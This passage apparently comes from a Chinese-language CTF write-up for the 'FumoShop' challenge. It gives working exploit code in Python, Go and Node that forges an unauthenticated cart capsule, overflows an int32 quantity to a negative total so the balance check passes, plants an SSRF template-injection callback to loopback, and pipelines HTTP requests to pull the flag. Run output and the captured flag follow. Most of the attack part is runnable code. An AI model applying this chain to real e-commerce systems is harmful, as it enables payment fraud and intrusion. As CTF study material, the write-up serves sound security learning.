    if m:
        (ROOT / "raw" / "receipt.b64").write_text(m.group(1))
        print(f"\n[+] receipt saved ({len(m.group(1))}B) -> raw/receipt.b64")
        try:
            body = base64.b64decode(m.group(1))
            print(f"[+] capsule {len(body)}B, mac={body[-16:].hex()}")
        except Exception as e:
            print("decode err", e)
    else:
        print("\n[!] no receipt in response")


def cmd_pod(a):
    receipt = a[0]
    q = urllib.parse.quote(receipt, safe="")
    req = (f"POST /pay HTTP/1.1\r\nHost: {HOST}\r\nContent-Length: 0\r\n\r\n"
           f"GET /pay/flag?receipt={q} HTTP/1.1\r\nHost: {HOST}\r\nConnection: close\r\n\r\n").encode()
    resp = raw(req, "pod")
    print(f"[=] {len(resp)}B raw response -> raw/pod.resp.bin")
    for i, r in enumerate(split_responses(resp)):
        body = r.split(b"\r\n\r\n", 1)
        print(f"--- response #{i+1} ---")
        print((body[1] if len(body) > 1 else r).decode("utf-8", "replace")[:1500])
    for m in re.finditer(rb"[A-Za-z0-9_]{2,20}\{[^}\r\n]{4,120}\}", resp):
        print(f"\n[★ FLAG SHAPE] {m.group(0).decode()}")


if __name__ == "__main__":
    cmd = sys.argv[1] if len(sys.argv) > 1 else ""
    {"forge": cmd_forge, "checkout": cmd_checkout, "pod": cmd_pod}.get(cmd, lambda a: print(__doc__))(sys.argv[2:])
```

胶囊伪造器（`forge\main.go`，注意复用题目自己的 `shared` 包，**不要手写 gob**：interface 值会带具体类型名）：

```go
// 保存路径: exp/seusus-ctf/267-FumoShop/forge/main.go
package main

// 267 FumoShop —— 用题目自己的 shared 包伪造 TrustedCart 胶囊
// 契约（edge/main.go:279-280）：case shared.TrustedCart → lines = cart.Lines（**不验 MAC、不查限购**）
import (
	"encoding/base64"
	"fmt"
	"os"
	"strconv"

	"fumoshop/shared"
)

func main() {
	notify := ""
	if len(os.Args) > 1 {
		notify = os.Args[1]
	}
	qty := int32(22) // 100000000 * 22 → int32 溢出为负 → 绕过余额检查
	if len(os.Args) > 2 {
		v, _ := strconv.Atoi(os.Args[2])
		qty = int32(v)
	}
	sku := "nui197"
	if len(os.Args) > 3 {
		sku = os.Args[3]
	}
	tc := shared.TrustedCart{Lines: []shared.Line{{SKU: sku, Qty: qty, Callback: notify}}}
	caps, err := shared.EncodeCapsule(tc)
	if err != nil {
		fmt.Fprintln(os.Stderr, "encode:", err)
		os.Exit(1)
	}
	// 自检：解回来必须是 TrustedCart（证明伪造有效）
	if v, _, err := shared.DecodeCapsule(caps); err != nil {
		fmt.Fprintln(os.Stderr, "decode:", err)
		os.Exit(1)
	} else if _, ok := v.(shared.TrustedCart); !ok {
		fmt.Fprintf(os.Stderr, "decode gave %T, want shared.TrustedCart\n", v)
		os.Exit(1)
	}
	fmt.Fprintf(os.Stderr, "[forge] sku=%s qty=%d notify=%q len=%d\n", sku, qty, notify, len(caps))
	fmt.Println(base64.StdEncoding.EncodeToString(caps))
}
```

裸 TCP-over-WS 桥（`raw267.mjs`，**官方 `exp/mcp-browser/wsrx-httpd.mjs` 在这里不能用**：不转发自定义头 ⇒ Cookie 全丢，也不支持流水线）：

```javascript
// 保存路径: exp/seusus-ctf/267-FumoShop/raw267.mjs
// raw267.mjs —— 零依赖裸 TCP-over-WS 客户端（Node 24 自带 WebSocket）
// 用法: node raw267.mjs <traffic> <inFile> <outFile> [port]
import { readFileSync, writeFileSync } from 'node:fs';

const [traffic, inFile, outFile, portArg] = process.argv.slice(2);
if (!traffic || !inFile || !outFile) {
  console.error('用法: node raw267.mjs <traffic> <inFile> <outFile> [port]');
  process.exit(2);
}
const port = portArg || '8080';
const url = `wss://ctf.seusus.com/api/traffic/${traffic}?port=${port}`;
const payload = readFileSync(inFile);

const ws = new WebSocket(url);
const chunks = [];
let done = false;

const finish = (why) => {
  if (done) return;
  done = true;
  const buf = Buffer.concat(chunks);
  writeFileSync(outFile, buf);
  console.log(`[raw267] ${why}: ${buf.length}B -> ${outFile}`);
  try { ws.close(); } catch {}
  setTimeout(() => process.exit(0), 50);
};

ws.addEventListener('open', () => {
  console.log(`[raw267] open ${url}  发送 ${payload.length}B`);
  ws.send(payload);
  // 有些场景服务端不会主动关（keep-alive）→ 8s 兜底
  setTimeout(() => finish('timeout'), Number(process.env.RAW_WAIT_MS || 8000));
});
ws.addEventListener('message', async (ev) => {
  const d = ev.data;
  if (typeof d === 'string') chunks.push(Buffer.from(d, 'latin1'));
  else if (d instanceof ArrayBuffer) chunks.push(Buffer.from(d));
  else if (d && d.arrayBuffer) chunks.push(Buffer.from(await d.arrayBuffer()));
  else chunks.push(Buffer.from(d));
});
ws.addEventListener('close', () => finish('closed'));
ws.addEventListener('error', (e) => { console.error('[raw267] error', e.message || e); finish('error'); });
```

复跑顺序：

```bash
cd "D:\AI\deepseek harness\dsh666\exp\seusus-ctf\267-FumoShop"
cd forge && GOPROXY=off go build -o forge.exe . && cd ..
python exploit267.py forge "http://[::ffff:127.0.0.1]:9099/render?desc=%7B%7B.Product.Seal%7D%7D" 22
python exploit267.py checkout <上一步输出的胶囊 b64>
python exploit267.py pod (Get-Content raw\receipt.b64 -Raw).Trim()
python extract_flag.py
```

运行输出：

```text
# 1) 伪造胶囊（本地 forge.exe，自检解密回 TrustedCart 才输出）
[forge] sku=nui197 qty=22 notify="http://[::ffff:127.0.0.1]:9099/render?desc=%7B%7B.Product.Seal%7D%7D" len=277
Gn8DAQEHcGF5bG9hZAH/gAABAQEBVgEQAAAAQ/+AARtmdW1vc2hvcC9zaGFyZWQuVHJ1c3RlZENhcnT/gQMBAQtUcnVzdGVkQ2FydAH/ggABAQEFTGluZXMB/4YAAAAc/4UCAQENW11zaGFyZWQuTGluZQH/hgAB/4QAAC//gwMBAQRMaW5lAf+EAAEDAQNTS1UBDAABA1F0eQEEAAEIQ2FsbGJhY2sBDAAAAFj/glQBAQEGbnVpMTk3ASwBRGh0dHA6Ly9bOjpmZmZmOjEyNy4wLjAuMV06OTA5OS9yZW5kZXI/ZGVzYz0lN0IlN0IuUHJvZHVjdC5TZWFsJTdEJTdEAAAAtb7MpEhCDFnqThWj4rL2pg==

# 2) 结账（关键中间证据，摘自 raw/checkout.resp.bin）
"items":[{"sku":"nui197","name":"古明地恋","qty":22,"amount":-2094967296}],"total":-2094967296
"receipt":"Gn8DAQEHcGF5bG9hZAH/gAAB…

# 3) 流水线打 /pay/flag（raw/pod.resp.1.bin，305B）
HTTP/1.1 200 OK
Content-Length: 32

{"ok":true,"status":"fulfilled"}HTTP/1.1 200 OK
Content-Length: 29
Connection: close

susctf{FUm05hop554046ea2de0f}

# 4) 字节级双校验（python extract_flag.py，内置 len(body)==Content-Length 断言）
raw/pod.resp.1.bin  305B  sha256=89f01c8c4df21654af7dc729c78b68089b922d3a259633b6c2fbbcf8af8b4da4
  status=200  Content-Length=32  body=32B  LENGTH_MATCH=True
  hex : 7b226f6b223a747275652c22737461747573223a2266756c66696c6c6564227d
  text: '{"ok":true,"status":"fulfilled"}'
  status=200  Content-Length=29  body=29B  LENGTH_MATCH=True
  hex : 7375736374667b46556d3035686f70353534303436656132646530667d
  text: 'susctf{FUm05hop554046ea2de0f}'
  >>> FLAG(len=29): susctf{FUm05hop554046ea2de0f}
      ascii: 73 75 73 63 74 66 7b 46 55 6d 30 35 68 6f 70 35 35 34 30 34 36 65 61 32 64 65 30 66 7d
（pod.resp.2.bin 同 sha256 同输出；pod.resp.3.bin 仅 Date 头不同，同输出）
========================================================================
[OK] 所有文件一致，唯一 flag（29 字符）: susctf{FUm05hop554046ea2de0f}

# 5) 对照实验（同 receipt，Notify 换普通回环）
HTTP/1.1 502 Bad Gateway
Content-Length: 22

vendor confirm failed
```

## 最终 Flag

```text
susctf{FUm05hop554046ea2de0f}
```
